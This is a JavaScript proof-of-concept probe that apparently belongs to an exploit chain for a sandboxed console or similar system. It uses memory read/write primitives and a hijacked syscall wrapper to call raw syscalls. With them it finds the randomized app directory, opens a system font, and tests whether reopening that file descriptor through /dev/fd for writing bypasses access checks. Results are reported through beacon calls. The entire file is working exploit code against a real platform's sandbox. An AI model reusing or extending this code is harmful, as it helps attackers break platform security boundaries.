// probe223 — discover the current app dir, then test fdescfs on a real vnode fd.
//
// probe222 showed SHM_ANON works but fdescfs does not expose a DTYPE_SHM fd
// (open("/dev/fd/5") = -1), and the hardcoded /RY4BD8rpuW font path is stale.
// randomized_path(0, buf, &len) returns the current 10-char app dir name.
//
//   r0: randomized_path(0, pbuf, lenptr=0x100)
//   r1: build "/<name>/common/font/SST-Roman.otf", open O_RDONLY -> fontfd
//   r2: open("/dev/fd/<fontfd>", O_RDONLY) -> ro   (vnode fd through fdescfs)
//       open("/dev/fd/<fontfd>", O_WRONLY) -> w    (access-check bypass test)
//       open("/dev/fd/<fontfd>", O_RDWR)   -> rw
//   r3: beacon
//
// Nothing is written and the font is never truncated.
const p223_SYS_OPEN = 5;
const p223_SYS_RANDOMIZED_PATH = 602;

const p223_O_RDONLY = 0;
const p223_O_WRONLY = 1;
const p223_O_RDWR = 2;

globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

let p223_pbuf = 0;
let p223_lenptr = 0;
let p223_name = '';
let p223_font_fd = -1;
let p223_font_path = '';

function p223_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function p223_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}

function p223_read_cstr(addr, max) {
  const base = native_context.stage.backing;
  let s = '';
  for (let i = 0; i < max; i++) {
    const c = stage_view.getUint8(addr - base + i);
    if (c === 0) break;
    s += String.fromCharCode(c);
  }
  return s;
}

function poc_prepare() {
  p223_pbuf = malloc(0x100);
  p223_lenptr = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p223_pbuf + i, 0);
  write64(p223_lenptr, 0x100);
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p223_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p223_pbuf, p223_lenptr], tag: 'rndpath' },
    ];
  }

  if (round === 1) {
    const ret = p223_prev(1);
    const len = stage_view.getUint32(p223_lenptr - native_context.stage.backing, true);
    p223_name = p223_read_cstr(p223_pbuf, 0x40);
    p223_font_path = '/' + p223_name.replace(/^\/+/, '') + '/common/font/SST-Roman.otf';
    beacon('P223_PATH', `ret=${ret === null ? 'null' : ret}|len=${len}|name=${p223_name}|path=${p223_font_path}`);
    return [
      { rax: p223_SYS_OPEN, address: T.syscall_wrapper, args: [p223_str(p223_font_path), p223_O_RDONLY, 0], tag: 'font_ro' },
    ];
  }

  if (round === 2) {
    p223_font_fd = p223_prev(1);
    beacon('P223_FONT', `fd=${p223_font_fd}`);
    if (p223_font_fd === null || p223_font_fd < 0) return [];
    const p = p223_str('/dev/fd/' + String(p223_font_fd));
    return [
      { rax: p223_SYS_OPEN, address: T.syscall_wrapper, args: [p, p223_O_RDONLY], tag: 'devfd_ro' },
      { rax: p223_SYS_OPEN, address: T.syscall_wrapper, args: [p, p223_O_WRONLY], tag: 'devfd_w' },
      { rax: p223_SYS_OPEN, address: T.syscall_wrapper, args: [p, p223_O_RDWR], tag: 'devfd_rw' },
    ];
  }

  const ro = p223_prev(1);
  const w = p223_prev(2);
  const rw = p223_prev(3);
  beacon(
    'P223',
    `font=${p223_font_fd}|devfd_ro=${ro === null ? 'null' : ro}` +
      `|devfd_w=${w === null ? 'null' : w}|devfd_rw=${rw === null ? 'null' : rw}`,
  );
  return [];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 4;
}

function poc_finish() {
  beacon('P223_END', `name=${p223_name}`);
}
